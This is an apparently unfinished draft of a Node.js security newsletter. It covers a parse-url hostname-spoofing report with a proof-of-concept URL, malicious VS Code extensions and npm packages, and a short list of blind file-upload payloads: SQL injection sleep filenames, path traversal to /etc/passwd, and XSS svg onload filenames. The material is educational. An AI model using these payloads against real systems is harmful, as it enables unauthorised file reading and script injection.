---
title: "Exploitation"
author: "Liran Tal"
description: 
pubDate: 2025-03-17
slug: "d"
draft: true
image: ~/../public/images/newsletter/support-for-nodejs-config-file.png
---

## Security Vulnerability Reports

[Hostname Spoofing in ionicabizau/parse-url](https://huntr.com/bounties/3587a567-7fcd-4702-b7c9-d9ca565e3c62) - A security report demonstrates how `parse-url` parses http(s) URLs incorrectly, identifies its protocol as ssh, and its host name is also parsed incorrectly.

Given URL: `https://www.google.com:x@fakesite.com:x`

```sh
# node -e 'const parseUrl=require("parse-url");console.log(parseUrl("https://www.google.com:x@fakesite.com:x"))'
{
  protocols: [ 'ssh' ],
  protocol: 'ssh',
  port: '',
  resource: 'www.google.com',
  host: 'www.google.com',
  user: 'git',
  password: '',
  pathname: '/x',
  hash: '',
  search: '',
  href: 'https://www.google.com:x@fakesite.com:x',
  query: {},
  parse_failed: false
}
```

## Malicious VS Code Extensions

[Destroyed by a Malicious VS Code Extension](https://x.com/LehmannLorenz/status/1841545179825942991) - On October 2024, Lorenz Lehmann shared in a tweet how his PC was nearly compromised by a malicious VS Code extension. With just one click, he installed a malicious extension that could have compromised his PC. Luckily, his PC doesn't run on Windows.

![malicious vs code extension](/images/newsletter/malicious-vs-code-extension.png)

## Supply Chain Security Risks on NPM

[Cycode Finds Malicious Code Hidden in NPM Packages](https://cycode.com/blog/malicious-code-hidden-in-npm-packages/) - On 16th of February, 2025, Cycode published a write-up with their finding of packages that contained obfuscated code on npm that communicate with a remote server 

![cycode finds malicious code hidden in npm packages](/images/newsletter/cycode-finds-malicious-code-hidden-in-npm-packages.png)

## Blind File Upload Payloads

SQL Injection payloads:

```
'sleep(20).jpg
sleep(25)-- -.jpg
```

Path Traversal payloads:

```
../../etc/passwd/logo.png
../../../logo.png
```

Cross-site Scripting payloads:

```
-> Set file name filename="svg onload=alert(document.domain)>" , filename="58832_300x300.jpg<svg onload=confirm()>"
```

---

# 




## 📦 On npm

-

## ❗ New Security Vulnerabilities

- **@jmondi/url-to-png** found vulnerable to CVE-2024-37169 [Path Traversal](https://security.snyk.io/vuln/SNYK-JS-JMONDIURLTOPNG-7244621), 11 Jun 2024

## 🔮 A Node.js Security Tip

